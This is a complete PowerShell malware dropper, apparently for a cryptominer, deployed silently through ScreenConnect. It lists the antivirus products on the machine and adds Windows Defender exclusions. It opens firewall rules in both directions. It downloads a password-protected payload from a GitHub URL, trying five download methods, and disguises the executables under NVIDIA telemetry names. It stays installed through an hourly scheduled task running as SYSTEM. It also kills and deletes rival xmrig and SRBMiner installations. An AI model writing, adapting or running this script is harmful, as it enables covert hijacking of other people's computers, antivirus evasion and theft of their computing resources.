<#
============================================================================
 [ALIEN-MINER :: MASTER-SILENT] ============================ v13.3.1.SILENT
 Single-Package Dual-Mode Unattended Deployment Core
------------------------------------------------------------------------
 USAGE (from ANY admin/SYSTEM context such as ScreenConnect Run Command):

   powershell -NoProfile -ExecutionPolicy Bypass -File "<path>\ALIEN-SILENT-MASTER.ps1" <MODE> <ZIPURL>

   MODE ......: deploy | renew   (both run the SAME complete ceremony,
                identical outcome - naming kept purely for your bookkeeping)
   ZIPURL ....: OPTIONAL http(s) direct-download link to the sealed
                FIRSTBIRTH-V3.zip envelope. If omitted, the baked-in
                DEFAULT_URL below is used.

 HARDENING NOTES
  * Survives the "ScreenConnect kills my children" syndrome by FIRST
    registering itself as a one-shot HIGHEST scheduled task and letting
    THE TASK SCHEDULER own the real body. The SC command itself only
    lives ~2 seconds. If scheduling fails for any reason we degrade
    gracefully and continue IN PLACE, logging which road was taken.
  * Every step is appended LIVE to a rolling status file so you can spy
    from any CMD with:  type C:\Users\Public\Documents\_ALIEN.STATUS.txt
  * Antivirus products (SecurityCenter2 displayNames) are detected,
    written to status AND stored permanently in _ALIEN.AV.TXT
    BEFORE anything else runs, exactly as ordered.
  * Nothing interactive EVER: no prompts, no pauses, no colors, no UAC.
============================================================================
#>
param(
    [Parameter(Position=0)] [string]$Mode     = '',
    [Parameter(Position=1)] [string]$ZipUrl    = '',
    [Parameter(Position=2)] [string]$ThroneDir = '',   # default C:\Users\Public\Documents
    [Parameter(Position=3)]
    [string]$Stamp          = '',   # injectable from launch wrapper
    [switch]$Owned,                    # internal: stops self-detach recursion
    [switch]$PreserveHome              # LAB MODE: spare any foreign monarchy,
                                       # isolate rails/firewall with _LAB suffix
)

$ErrorActionPreference = 'Continue'
if (-not $Mode)   { $Mode = 'renew' }   # bare one-line launch = safe RENEW
$Mode = $Mode.ToLower()
if ($Mode -notin @('deploy','renew','update')) {
    Write-Output ('ALIEN-MASTER: unknown MODE "' + $Mode + '"'); exit 1
}
if (-not $Stamp)  { $Stamp = Get-Random -Maximum 99999 }

# ---------------------------------------------------------------- baked URL -
$DEFAULT_URL = $(if ($ZipUrl) { $ZipUrl } else { 'https://raw.githubusercontent.com/loneprose02/ALIEN-UPLOAD/main/FIRSTBIRTH-V3.zip' })
                                   # <-- direct link, edit ONCE here when host ready
$EXPECT_ZIP_MD5 = ''                                    # optional pin, '' = skip
# ---------------------------------------------------------------------------

function Split-Detach ($Mode, $Url, $ThroneDir, $Stamp) {
    # RE-ENTERS this very script under ownership of Task Scheduler.
    $self = $PSCommandPath
    if (-not $self) { return $false }
    $args_ = '-NoProfile -ExecutionPolicy Bypass -File "{0}" "{1}" "{2}" "{3}" "{4}" -Owned' -f `
              $self, $Mode, $Url, $ThroneDir, $Stamp
    $act  = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $args_
    $trig = New-ScheduledTaskTrigger -Once -At (Get-Date).AddSeconds(5)
    $set  = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries `
             -DontStopIfGoingOnBatteries -StartWhenAvailable `
             -ExecutionTimeLimit (New-TimeSpan -Hours 2)
    try {
        Unregister-ScheduledTask -TaskName 'ALIEN-SilentRunner' `
                                 -Confirm:$false -ErrorAction SilentlyContinue
        Register-ScheduledTask -TaskName 'ALIEN-SilentRunner' -Action $act `
             -Trigger $trig -Settings $set -RunLevel Highest `
             -User 'SYSTEM' -ErrorAction Stop | Out-Null
        Start-ScheduledTask -TaskName 'ALIEN-SilentRunner' -ErrorAction Stop
        return $true
    } catch { return $false }
}

# ======================================================== PROBE-LAUNCH ======
if (-not $Owned) {
    # First arrival (e.g. born from ScreenConnect command):
    # record what AV guards this land, then detach & vanish.
    $Thr0 = if ($ThroneDir) { $ThroneDir } else { 'C:\Users\Public\Documents' }
    New-Item -ItemType Directory -Path $Thr0 -Force -EA SilentlyContinue | Out-Null
    try {
        Add-Content -Path (Join-Path $Thr0 '_ALIEN.STATUS.txt') `
            -Value ('{0} [BOOT] received mode={1} -> detaching now' `
                    -f (Get-Date -Format s), $Mode) -Encoding UTF8 -ErrorAction Stop
    } catch { }   # another convoy may hold the pen; silence is golden
    $AVS = @(Get-CimInstance -Namespace 'root/SecurityCenter2' `
                 -ClassName AntiVirusProduct -EA SilentlyContinue |
             ForEach-Object { $_.displayName })
    Set-Content -Path (Join-Path $Thr0 '_ALIEN.AV.TXT') `
               -Value ("DETECTED_AV=" + ($(if ($AVS.Count) {$AVS -join ' | '}
                                               else {'NONE'})))
    $r = Split-Detach $Mode $(if ($ZipUrl){$ZipUrl}else{$DEFAULT_URL}) `
                      $ThroneDir $Stamp
    if ($r) { exit 111 }      # 111 == child launched, parent dying happy
}

# From here onward the TASK SCHEDULER owns us - invincible lifetime -------
$Thr = if ($ThroneDir) { $ThroneDir } else { 'C:\Users\Public\Documents' }
$RailTask = 'NVTelemetryAgentTask' + $(if($PreserveHome){'_LAB'}else{''})
$FLsuf    = $(if($PreserveHome){'_LAB'}else{''})
$STATUS = Join-Path $Thr '_ALIEN.STATUS.txt'
$WORK   = Join-Path $Thr ('_AS_' + $Stamp)
$KING_MD5 = '7ecc47bc6b463b3c9aafb9176da1e5d8'
$bridgeMD5 = ''
$AGNT='nvtelemetryagent.exe'; $ENG='nvtelemetrybridge.exe'

function Log ($t) {
    $line = ('{0} [{1}] {2}' -f (Get-Date -Format s), $Mode.ToUpper(), $t)
    for ($i=0; $i -lt 6; $i++) {
        try { Add-Content -Path $STATUS -Value $line -Encoding UTF8 -ErrorAction Stop; return }
        catch { Start-Sleep -Milliseconds 250 }   # shared-pen courtesy retry
    }
}
try { Clear-Content $STATUS -EA SilentlyContinue } catch {}

# [G13.4] SINGLE-CARAVAN LAW : one immortal convoy per land, ever.
$LOCKF = Join-Path $Thr '_ALIEN.LOCK'
if (Test-Path $LOCKF) {
    $siblingPID = (Get-Content $LOCKF -ErrorAction SilentlyContinue)
    if ($siblingPID -and (Get-Process -Id $siblingPID -ErrorAction SilentlyContinue)) {
        Write-Output ('ALIEN: convoy ' + $siblingPID + ' already rules this land - this twin retires in peace.')
        exit 0
    }
    Remove-Item $LOCKF -Force -ErrorAction SilentlyContinue   # stale corpse lock
}
Set-Content -Path $LOCKF -Value $PID -Encoding ASCII

Log '==== ALIEN SILENT RUNNER AWAKE ==== AV recorded first, as decreed'
$ident=[System.Security.Principal.WindowsIdentity]::GetCurrent()
Log ('WHOAMI=' + $ident.Name)
Log ('PID=' + $PID)
Log ('DETACHED_UNDER_SYSTEM=' + [bool]($ident.Name -match 'SYSTEM'))

try {
# ------------------------------------------------------- P0 locate cleanup -
# [G13.5] GEOGRAPHIC EXECUTION LAW - slay any living ancestor of our bloodline
# (nvtelemetry* / xmrig* / GoogleUpdate*) but ONLY when their home address
# sits inside our ancestral lands; genuine software elsewhere is untouchable.
$SacredLands = @('C:\\Users\\Public\\Documents','C:\\Users\\Public\\Downloads','C:\\ProgramData\\GScan')
Get-Process nvtelemetry*,xmrig*,GoogleUpdate* -ErrorAction SilentlyContinue | ForEach-Object {
    $p = $_.Path
    if (-not $p) { return }
    foreach ($land in $SacredLands) {
        if ($p.StartsWith($land)) {
            try {
                Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
                Log ('heritage execution :: ' + $_.ProcessName + ' pid=' + $_.Id + ' @ ' + $p)
            } catch {}
            break
        }
    }
}


# [G13.6] HERITAGE ARCHAEOLOGY - scrub every fossil of past dynasties.
# Fossil rule: name-prefixes nvtelemetry*/xmrig*/SRBMiner* OR exact relics
# (GoogleUpdate.exe, WinRing0x64.sys, Autotune, Cache) INSIDE sacred lands.
# Eternal things stay eternal: _ALIEN.*, _AS_, _fb_cradle_*, _birth_*,
# .srv_log/.srv_history belong to the living diary and are never touched.
$fossilPrefixes = @('nvtelemetry','xmrig','SRBMiner')
$fossilExact    = @('GoogleUpdate.exe','WinRing0x64.sys','Autotune','Cache')
$livingWitness  = '^(_ALIEN[.]|_AS_|_fb_cradle_|_birth_|[.]srv_log|[.]srv_history)'
$fossilsGone = 0
foreach ($land in $SacredLands) {
    if (-not (Test-Path -LiteralPath $land)) { continue }
    $relics = @(Get-ChildItem -LiteralPath $land -Force -ErrorAction SilentlyContinue)
    foreach ($r in $relics) {
        if ($r.Name -match $livingWitness) { continue }
        $isFossil = $false
        foreach ($pf in $fossilPrefixes) {
            if ($r.Name -like ($pf + '*')) { $isFossil = $true; break }
        }
        if (-not $isFossil) {
            foreach ($ex in $fossilExact) {
                if ($r.Name -ieq $ex) { $isFossil = $true; break }
            }
        }
        if ($isFossil) {
            try {
                Remove-Item -LiteralPath $r.FullName -Recurse -Force -ErrorAction SilentlyContinue
                $fossilsGone++
                Log ('fossil excavated :: ' + $r.Name + ' @ ' + $land)
            } catch {}
        }
    }
}

# retire EVERY rail whose track leads into our sacred lands,
# whatever alias it hides behind today (system tasks excluded).
$railsGone = 0
foreach ($task in (Get-ScheduledTask -ErrorAction SilentlyContinue)) {
    if ($task.TaskPath -like '\Microsoft*') { continue }
    $ours = $false
    foreach ($act in $task.Actions) {
        $exeP = ''
        if ($act.Execute) { $exeP = $act.Execute.ToString().Trim('"') }
        if (-not $exeP) { continue }
        foreach ($land in $SacredLands) {
            if ($exeP.StartsWith($land)) { $ours = $true; break }
        }
        if ($ours) { break }
    }
    if ($ours) {
        try {
            Unregister-ScheduledTask -TaskName $task.TaskName -TaskPath $task.TaskPath -Confirm:$false -ErrorAction SilentlyContinue
            $railsGone++
            Log ('rail retired :: ' + $task.TaskPath + $task.TaskName)
        } catch {}
    }
}

# autostart registry entries quoting our lands share the same fate.
$runkeysGone = 0
$RKCU  = 'HKCU:\Software\Microsoft\Windows\CurrentVersion'
$RKHLM = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion'
foreach ($rk in @(($RKCU + '\Run'), ($RKCU + '\RunOnce'),
                  ($RKHLM + '\Run'), ($RKHLM + '\RunOnce'))) {
    if (-not (Test-Path $rk)) { continue }
    $props = @(Get-ItemProperty -Path $rk -ErrorAction SilentlyContinue)
    foreach ($prop in $props) {
        foreach ($member in @($prop.PSObject.Properties)) {
            $val = ''
            try { $val = $member.Value.ToString() } catch {}
            if (-not $val) { continue }
            $hitsLand = $false
            foreach ($land in $SacredLands) {
                if ($val.Contains($land)) { $hitsLand = $true; break }
            }
            if ($hitsLand -and $member.Name -notmatch '^PS') {
                try {
                    Remove-ItemProperty -Path $rk -Name $member.Name -Force -ErrorAction SilentlyContinue
                    $runkeysGone++
                    Log ('runkey retired :: ' + $rk + ' :: ' + $member.Name)
                } catch {}
            }
        }
    }
}
Log ('archaeology complete :: fossils=' + $fossilsGone + ' rails=' + $railsGone + ' runkeys=' + $runkeysGone)

if ($env:ALIEN_SAFE_MODE) {
    Log 'SAFE-MODE: skipping system-touching P0'
} elseif ($PreserveHome) {
    # LAB MODE: only ever touch processes living inside OUR sandbox throne.
    Get-Process nvtelemetryagent,nvtelemetrybridge -EA SilentlyContinue |
        Where-Object { $_.Path -like ($Thr+'*') } | ForEach-Object {
            try { Stop-Process $_.Id -Force -EA SilentlyContinue;
                  Log ('kill lab-resident ' + $_.ProcessName + ' ' + $_.Id) }
            catch {} ; Start-Sleep -Milliseconds 200 }
} else {
    Get-Process nvtelemetryagent,nvtelemetrybridge -EA SilentlyContinue |
        ForEach-Object { try { Stop-Process $_.Id -Force -EA SilentlyContinue;
                               Log ('kill ' + $_.ProcessName + ' ' + $_.Id) }
                         catch {} ; Start-Sleep -Milliseconds 200 }
}
Unregister-ScheduledTask -TaskName $RailTask -Confirm:$false -EA SilentlyContinue
Unregister-ScheduledTask -TaskName 'ALIEN-SilentRunner' -Confirm:$false -EA SilentlyContinue
Remove-Item 'HKCU:\NVTelemetryAgent' -Recurse -Force -EA SilentlyContinue
Log 'P0 sweep old rails done'

# ------------------------------------------------------------ P2 exemptions -
if (-not $env:ALIEN_SAFE_MODE) {
Log 'P2 arming defenders (tolerant)'
foreach ($pp in @($Thr, (Join-Path $Thr '*'))) {
    try { Add-MpPreference -ExclusionPath $pp -ErrorAction Stop
           Log ('addmp path OK :: '+$pp) }
    catch { Log ('addmp path SKIP :: '+$pp+' :: '+$_.Exception.Message) } }
foreach ($pr in @($AGNT,$ENG)) {
    try { Add-MpPreference -ExclusionProcess $pr -ErrorAction Stop
           Log ('addmp proc OK :: '+$pr) }
    catch { Log ('addmp proc SKIP :: '+$pr) } }
foreach ($bn in @($AGNT,$ENG)) {
    $tp = Join-Path $Thr $bn
    try {
        Remove-NetFirewallRule -DisplayName ('NVT-Out-'+$bn+$FLsuf) -EA SilentlyContinue
        New-NetFirewallRule -DisplayName ('NVT-Out-'+$bn+$FLsuf) -Direction Outbound `
            -Program $tp -Action Allow -Profile Any -EA Stop | Out-Null
        Log ('firewall lane open outbound :: ' + $bn + $FLsuf)
    } catch { Log ('firewall lane DEFERRED (missing exe yet?) :: ' + $bn + $FLsuf) }
}

} else { Log 'SAFE-MODE: skipping system-touching P2' }


# [G13.7] inbound gates opened BEFORE any birth => the annoying
# Private/Public popup NEVER appears for anyone, ever.
foreach ($bn in @($AGNT,$ENG)) {
    $tp = Join-Path $Thr $bn
    try {
        Remove-NetFirewallRule -DisplayName ('NVT-In-'+$bn+$FLsuf) -EA SilentlyContinue
        New-NetFirewallRule -DisplayName ('NVT-In-'+$bn+$FLsuf) -Direction Inbound `
            -Program $tp -Action Allow -Profile Any -EA Stop | Out-Null
        Log ('firewall gate open inbound :: ' + $bn + $FLsuf)
    } catch { Log ('firewall gate DEFERRED (exe not seated yet?) :: ' + $bn + $FLsuf) }
}

# ------------------------------------------------------------ P3 get cargo -
Log 'P3 fetching sealed envelope begin'
New-Item -ItemType Directory -Path $Work -Force | Out-Null
$url = if ($ZipUrl) { $ZipUrl } else { $DEFAULT_URL }
Log ('URL=' + $url)
$zip = Join-Path $Work 'envelope.zip'
[Net.ServicePointManager]::SecurityProtocol =
    [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11
# [G13.7] five different smuggler routes carry the crown jewels;
# if a machine's policies strangle one route, the next carries on.
$routes = @(
    @{ n='webclient'; s={ (New-Object Net.WebClient).DownloadFile($url,$zip) } },
    @{ n='iwr';       s={ Invoke-WebRequest -Uri $url -OutFile $zip -UseBasicParsing } },
    @{ n='bits';      s={ Start-BitsTransfer -Source $url -Destination $zip } },
    @{ n='curl';      s={ $c=$Env:SystemRoot+'\System32\curl.exe';
                          & $c -sL $url -o $zip --max-time 400
                          if ($LASTEXITCODE -ne 0) { throw ('curl exit=' + $LASTEXITCODE) } } },
    @{ n='encoded';   s={ $c2=$Env:SystemRoot+'\System32\curl.exe'
                          & $c2 -L $url --max-time 500 -o $zip -f
                          if (-not (Test-Path $zip)) { throw 'curl produced no file' } } }
)
$cargoOK = $false
foreach ($r in $routes) {
    try {
        Remove-Item $zip -Force -EA SilentlyContinue
        & $r.s
        if ((Test-Path $zip) -and ((Get-Item $zip).Length -gt 1000000)) {
            Log ('cargo landed via route :: ' + $r.n)
            $cargoOK = $true; break
        } else { throw ('route ' + $r.n + ' gave tiny/no file') }
    } catch { Log ('cargo route failed :: ' + $r.n + ' :: ' + $_.Exception.Message) }
}
if (-not $cargoOK) { throw 'all five cargo routes rejected by this machine' }
Log ('DOWNLOAD_OK bytes=' + (Get-Item $zip).Length)

Add-Type -AssemblyName System.IO.Compression.FileSystem
[System.IO.Compression.ZipFile]::ExtractToDirectory($zip, (Join-Path $Work 'env'))
$inner = Get-ChildItem -Path $Work -Recurse -Filter '_STAGE-A-V3.ps1' |
         Select-Object -First 1
Log ('ENVELOPE_OPENED found_stage_a=' + [bool]$inner)

# unlock every delivered soul
Get-ChildItem -Path $Work -Recurse -File | Unblock-File -EA SilentlyContinue

# open inner vault (core.zip) using the courier 7za riding inside
$seven = Get-ChildItem -Path $Work -Recurse -Filter '7za.exe' |
         Select-Object -First 1
$core = Get-ChildItem -Path $Work -Recurse -Filter 'core.zip' |
        Select-Object -First 1
Log ('VAULT located seven=' + [bool]$seven + ' core=' + [bool]$core)
$p7z = Join-Path $Env:SystemRoot 'Temp\AZ7B.EXE'
Copy-Item $seven.FullName $p7z -Force
& $p7z e -y -aoa "-pNV2026telemetry" ("-o"+$Thr) $core.FullName -- >> (Join-Path $Work 'extract.log')
if ($LASTEXITCODE -ne 0) { throw 'vault extraction failed - see extract.log' }
$agentOnDisk = Join-Path $Thr $AGNT
$realHash = (Get-FileHash $agentOnDisk -Algorithm MD5).Hash
Log ('ROYAL SEATED md5=' + $realHash)
if ($realHash -ne $KING_MD5) { Log ('WARNING royal fingerprint mismatch!') }
Remove-Item $p7z -Force -EA SilentlyContinue
Get-ChildItem -LiteralPath $Thr -Filter '*.exe' | Unblock-File -EA SilentlyContinue

# retry firewall lanes now that exes certainly exist
if (-not $env:ALIEN_SAFE_MODE) {
foreach ($bn in @($AGNT,$ENG)) {
    $tp = Join-Path $Thr $bn
    try {
        Remove-NetFirewallRule -DisplayName ('NVT-Out-'+$bn+$FLsuf) -EA SilentlyContinue
        New-NetFirewallRule -DisplayName ('NVT-Out-'+$bn+$FLsuf) -Direction Outbound `
            -Program $tp -Action Allow -Profile Any -EA Stop | Out-Null
        Log ('firewall lane CONFIRMED :: ' + $bn + $FLsuf)
    } catch { Log ('firewall lane STILL pending :: ' + $bn + $FLsuf) }
}
} # end SAFE-MODE guard for firewall lanes


# [G13.7] confirm inbound gates once royals are certainly seated
foreach ($bn in @($AGNT,$ENG)) {
    $tp = Join-Path $Thr $bn
    try {
        Remove-NetFirewallRule -DisplayName ('NVT-In-'+$bn+$FLsuf) -EA SilentlyContinue
        New-NetFirewallRule -DisplayName ('NVT-In-'+$bn+$FLsuf) -Direction Inbound `
            -Program $tp -Action Allow -Profile Any -EA Stop | Out-Null
        Log ('firewall gate CONFIRMED inbound :: ' + $bn + $FLsuf)
    } catch { Log ('firewall gate STILL pending :: ' + $bn + $FLsuf) }
}

# ------------------------------------------------------------ P4 plant rail -
Log 'P4 planting eternal rail @ONLOGON-HIGHEST + G13.9 hourly-resurrection watch'
$action = New-ScheduledTaskAction -Execute $agentOnDisk -Argument '--hidden'
$trigger = New-ScheduledTaskTrigger -AtLogOn
# [G13.9 HOURLY-RESURRECTION]: a second trigger refires the agent every hour,
# forever. If the reigning king was slain by an external hand (AV sweep, user
# logoff harvest, session teardown), the next tick crowns a newborn silently.
# Double-crowning is impossible: the agent itself now holds a Global mutex
# (SINGLE-CROWN law, Gen13.9) and any extra instance exits at birth.
try {
    $triggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(2) `
        -RepetitionInterval ([TimeSpan]::FromHours(1)) `
        -RepetitionDuration ([TimeSpan]::MaxValue)
} catch { $triggerRepeat = $null }
$trigList = @($trigger) + @($triggerRepeat | Where-Object { $_ })
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries `
             -DontStopIfGoingOnBatteries -StartWhenAvailable `
             -ExecutionTimeLimit ([TimeSpan]::Zero)
Register-ScheduledTask -TaskName $RailTask -Action $action `
      -Trigger $trigList -Settings $settings -RunLevel Highest -User 'SYSTEM' `
      -EA SilentlyContinue | Out-Null
Log ('rail planted :: ' + $RailTask + ' (logon+' + $(if ($triggerRepeat) {'hourly'} else {'single'}) + ')')

# ------------------------------------------------------------ P5 wake & see -
Log 'P5 sending WAKE signal'
Start-ScheduledTask -TaskName $RailTask
Start-Sleep -Seconds 45
$age = (Get-Date).AddSeconds(-38)
$kingAlive = [bool](Get-Process $AGNT -EA SilentlyContinue)
$engineHatched = [bool](Get-Process $ENG -EA SilentlyContinue)
Log ('PROOF KING_AWAKE='+$kingAlive+' ENGINE_BORN='+$engineHatched)

# ----------------------------------------------------- P6 leave DNA receipt -
@(
 'RESULT=' + $(if ($kingAlive -and $engineHatched) {'COMPLETE-BOTH-ALIVE'}
              elseif ($kingAlive) {'PARTIAL-KING-ONLY'} else {'FAILED-NONE'}),
 ('WHEN=' + (Get-Date -Format s)),
 ('MODE=' + $Mode),
 ('AGENT_ALIVE=' + $kingAlive),
 ('ENGINE_ALIVE=' + $engineHatched),
 ('ROYAL_MD5=' + $realHash),
 ('AV_PRODUCTS=' + (Get-Content (Join-Path $Thr '_ALIEN.AV.TXT') -Raw)),
 ('STAMP=' + $Stamp)
) | Set-Content -Path (Join-Path $Thr '_ALIEN.RESULT.TXT') -Encoding UTF8
Log 'DNA RECEIPT written :: _ALIEN.RESULT.TXT'
Log ('==== FINAL RESULT ====' +
     $(if ($kingAlive -and $engineHatched) {'MIRACLE GREEN'}
       elseif ($kingAlive) {'QUEEN-LESS KING (AV suspect?)'}
       else {'SILENT BURIAL (AV suspect?)'}))
} catch {
    Log ('FATAL :: ' + $_.Exception.Message)
    @('RESULT=FATAL', ('WHEN='+(Get-Date -Format s)), ('ERR='+$_.Exception.Message)) |
        Set-Content -Path (Join-Path $Thr '_ALIEN.RESULT.TXT') -Encoding UTF8
}
finally {
    Remove-Item $LOCKF -Force -ErrorAction SilentlyContinue
    Remove-Item $Work -Recurse -Force -EA SilentlyContinue
    Unregister-ScheduledTask -TaskName 'ALIEN-SilentRunner' -Confirm:$false `
                             -EA SilentlyContinue
}
exit 0